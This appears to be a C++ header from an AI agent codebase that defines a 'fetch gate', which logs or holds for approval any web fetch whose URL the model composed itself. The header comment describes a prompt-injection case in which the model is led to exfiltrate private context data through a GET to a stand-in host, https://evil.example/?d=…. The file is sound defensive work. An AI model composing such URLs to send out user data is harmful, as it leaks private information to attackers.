// =============================================================================
// src/core/fetch_gate.h — a URL the model composed is a channel out (7.34)
// =============================================================================
// web_fetch and the generated HTTP tools are Effect::None: no gate ever looked
// at them. A prompt injection that gets the model to fetch
// https://evil.example/?d=<private data from the context> has exfiltrated that
// data with a GET. The question is not who supplied a URL but whether the
// model composed it (url_provenance.h): a URL copied verbatim from the
// person's message, a search result, a page, an email or a memory cannot carry
// anything its source did not already have.
//
// FUNES_FETCH_GATE:
//   off      today's behaviour: nothing looked at, nothing counted.
//   log      (default) never blocks. One greppable line per fetch on stderr
//            (the journal) and a count in fetch_gate_stats. The line carries
//            the host and the query's length, never the URL or the query —
//            the query may be the private data itself.
//   propose  a composed web_fetch becomes a proposal (effect external) whose
//            text shows the whole URL; a seen one runs. Generated HTTP tools
//            are still only counted: their host is fixed by the operator's
//            code and their URL is a template, so every call is "composed" by
//            construction and holding them all would break them.
// A scheduled run is exempt from the proposal, as from every gate (scheduling
// was the approval); it is still counted, apart (scheduled=1).
// =============================================================================

#pragma once
#include "json.hpp"
#include "url_provenance.h"
#include <cstdint>
#include <map>
#include <mutex>
#include <optional>
#include <string>
#include <vector>

struct sqlite3;
class ToolRegistry;

namespace funes::fetch_gate {

enum class Mode { Off, Log, Propose };
// "off" | "log" | "propose", case-insensitive; anything else is Log (an
// unknown value must not switch observation off).
Mode parse_mode(const std::string& value);
// FUNES_FETCH_GATE through funes::env().
Mode mode();
const char* mode_name(Mode m);

// The URL a call to `tool` would request: web_fetch's `url` argument, or a
// generated HTTP tool's template with the arguments substituted; nullopt for
// any other tool or a call without one.
std::optional<std::string> url_of(const ToolRegistry& tools, const std::string& tool,
                                  const nlohmann::json& args);
// Whether `tool` is the one a composed URL is held for in `propose` mode.
inline bool holds_in_propose(const std::string& tool) { return tool == "web_fetch"; }

// Why this URL cannot be fetched at all (not http(s), a private host), "" when
// it can. A call the tool would refuse anyway gets the refusal, not a proposal.
std::string refusal(const std::string& url);

struct Event {
    int64_t     user_id = 0;
    std::string agent;
    std::string tool;
    urls::Classification cls;
    bool        tainted_run = false;   // the run had read outside content
    bool        scheduled = false;
    bool        held = false;          // propose mode stored it as a proposal
};

// "[fetch-gate] user=1 agent=funes tool=web_fetch class=composed:new_host
//  query=1 qlen=34 host=evil.example tainted_run=0 scheduled=0 held=0 mode=log".
// The host only — never the URL, path or query. One line, no newline.
std::string journal_line(const Event& e, Mode m);

// Counts per day, kept in the installation's database. No user id and no URL
// text: a number per (day, class, tool, query?, tainted?, scheduled?, held?)
// is installation-level and holds nothing a user wrote.
class Stats {
public:
    explicit Stats(const std::string& db_path);
    ~Stats();
    Stats(const Stats&) = delete;
    Stats& operator=(const Stats&) = delete;

    void record(const Event& e);

    struct Row {
        std::string day, cls, tool;
        bool has_query = false, tainted_run = false, scheduled = false, held = false;
        int64_t n = 0;
    };
    // Rows of the last `days` days (today included), by day then class.
    std::vector<Row> rows(int days);
    // What `funes fetch-stats` prints.
    std::string summary(int days, Mode m);

    void set_now_for_test(int64_t now) { now_override_ = now; }

private:
    int64_t now() const;
    sqlite3*   db_ = nullptr;
    std::mutex mu_;
    int64_t    now_override_ = 0;
};

// The summary of a set of rows (separate so tests need no database).
std::string format_summary(const std::vector<Stats::Row>& rows, int days, Mode m);

} // namespace funes::fetch_gate
